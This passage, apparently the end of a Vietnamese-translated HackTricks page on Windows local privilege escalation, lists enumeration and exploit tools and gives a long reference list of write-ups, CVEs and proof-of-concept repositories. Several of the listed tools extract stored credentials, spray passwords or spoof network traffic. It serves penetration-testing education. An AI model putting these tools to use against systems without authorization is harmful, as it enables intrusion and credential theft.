- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Từ LOCAL SERVICE hoặc NETWORK SERVICE lên toàn quyền

**Đọc:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Trợ giúp thêm

[Các tệp nhị phân impacket tĩnh](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Công cụ hữu ích

**Công cụ tốt nhất để tìm các phương thức leo thang đặc quyền cục bộ trên Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Kiểm tra cấu hình sai và các tệp nhạy cảm (**[**xem tại đây**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Đã phát hiện.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Kiểm tra một số cấu hình sai có thể có và thu thập thông tin (**[**xem tại đây**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Kiểm tra cấu hình sai**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Trích xuất thông tin phiên đã lưu của PuTTY, WinSCP, SuperPuTTY, FileZilla và RDP. Dùng -Thorough khi chạy cục bộ.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Trích xuất thông tin đăng nhập từ Credential Manager. Đã phát hiện.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Phun các mật khẩu thu thập được trên miền**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh là công cụ giả mạo ADIDNS/LLMNR/mDNS và tấn công trung gian (man-in-the-middle) viết bằng PowerShell.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Liệt kê cơ bản để tìm cách leo thang đặc quyền trên Windows**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Tìm kiếm các lỗ hổng leo thang đặc quyền đã biết (ĐÃ LỖI THỜI, thay bằng Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Kiểm tra cục bộ **(Cần quyền quản trị viên)**

**Tệp thực thi**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Tìm kiếm các lỗ hổng leo thang đặc quyền đã biết (cần biên dịch bằng VisualStudio) ([**bản biên dịch sẵn**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Liệt kê máy chủ để tìm các cấu hình sai (thiên về công cụ thu thập thông tin hơn là leo thang đặc quyền) (cần được biên dịch) ([**bản biên dịch sẵn**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Trích xuất thông tin xác thực từ nhiều phần mềm (có tệp exe biên dịch sẵn trên GitHub)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- Bản chuyển của PowerUp sang C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Kiểm tra cấu hình sai (tệp thực thi đã biên dịch sẵn trên GitHub). Không khuyến nghị. Công cụ này hoạt động không tốt trên Win10.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Kiểm tra các cấu hình sai có thể xảy ra (exe từ Python). Không khuyến nghị. Công cụ này hoạt động không tốt trên Win10.

**Tập lệnh Bat**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Công cụ được tạo dựa trên bài đăng này (không cần accesschk để hoạt động đúng, nhưng có thể sử dụng nó).

**Cục bộ**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Đọc kết quả của **systeminfo** và đề xuất các khai thác có thể hoạt động (Python chạy cục bộ)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Đọc kết quả của **systeminfo** và đề xuất các khai thác có thể hoạt động (Python chạy cục bộ)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Bạn cần biên dịch dự án bằng phiên bản .NET phù hợp ([xem tại đây](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Để xem phiên bản .NET đã cài đặt trên máy chủ nạn nhân, bạn có thể chạy:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Các nguyên tắc cơ bản về leo thang đặc quyền trên Windows](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Leo thang đặc quyền bằng cách khai thác quyền thư mục yếu](http://www.greyhathacker.net/?p=738)
- [3] [Leo thang đặc quyền trên Windows - tài liệu tóm tắt](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Hội thảo leo thang đặc quyền cục bộ trên Windows / Linux](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Tấn công Windows: AT là màu đen mới (Rob Fuller & Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Leo thang đặc quyền - Windows - Hướng dẫn OSCP toàn diện](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - Leo thang đặc quyền - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Hướng dẫn leo thang đặc quyền trên Windows](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Danh sách kiểm tra leo thang đặc quyền trên Windows](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Leo thang đặc quyền trên Windows](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Các phương pháp leo thang đặc quyền trên Windows dành cho chuyên gia kiểm thử xâm nhập](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: Lừa đảo qua email bằng macro VBA trong Word qua SMTP → giải mã thông tin xác thực hMailServer → khai thác Veeam CVE-2023-27532 để có quyền SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: Rò rỉ chuỗi định dạng + tràn bộ đệm ngăn xếp → ROP với VirtualAlloc (RCE) và đánh cắp token nhân](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – Truy đuổi Silver Fox: Mèo vờn chuột trong bóng tối của nhân](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – Lỗ hổng hệ thống tệp có đặc quyền trong một hệ thống SCADA](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Công cụ kiểm thử liên kết tượng trưng – cách sử dụng CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [Liên kết về quá khứ. Lạm dụng liên kết tượng trưng trên Windows](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [Vĩnh biệt RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [RegPwn BOF (bản chuyển BOF cho Cobalt Strike)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js Trust Falls: Phân giải mô-đun nguy hiểm trên Windows](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Mô-đun Node.js: tải từ các thư mục `node_modules`](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [Trình giám sát quy trình (Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - Các thử thách trong danh sách kiểm tra C/C++, đã giải](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - Hàm RtlQueryRegistryValues](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [Thư viện PowerShell - NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [vùng bảo mật - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - Chiếm quyền các tệp nhị phân dịch vụ](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own với Microslop: Kết hợp CLDFLT và các điều kiện tranh chấp trong nhân DirectX để nâng quyền cục bộ trên Windows](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [Một I/O Ring thống trị tất cả: Nguyên thủy khai thác đọc/ghi đầy đủ trên Windows 11](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [Lạm dụng việc xóa tệp tùy ý để nâng quyền và các thủ thuật hữu ích khác](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC - mã khai thác FilesystemEoPs](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – Tấn công WSUS phần 2: CVE-2020-1013, lỗ hổng nâng quyền cục bộ zero-day trên Windows 10](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7: Khám phá Trình quản lý thông tin xác thực và Windows Vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n - PoC CVE-2019-1388](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com - Ủy quyền bị giới hạn dựa trên tài nguyên Kerberos: Khi thay đổi hình ảnh dẫn đến nâng quyền](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com - Trích xuất khóa riêng SSH từ tác nhân SSH của Windows 10](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
- [38] [SpecterOps – Biến máy chủ cập nhật doanh nghiệp thành nhà máy cửa hậu (0_o) – Phần 1](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – Biến máy chủ cập nhật doanh nghiệp thành nhà máy cửa hậu (0_o) – Phần 2](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – Không đáng ngờ với WSUS](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence - Nâng quyền thông qua xóa thư mục Windows Installer của Microsoft](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [Trung tâm Ứng phó Bảo mật Microsoft - CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec - Total Recall: Lần theo các bước quay lại NT AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group - Khuyến cáo về leo thang đặc quyền thông qua độ lệch bộ nhớ dùng chung của Windows MIDI Services](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
- [45] [HTB: Eloquia - thay thế tệp thực thi dịch vụ .NET bị khóa](https://0xdf.gitlab.io/2026/10/17/htb-eloquia.html)
{{#include ../../banners/hacktricks-training.md}}
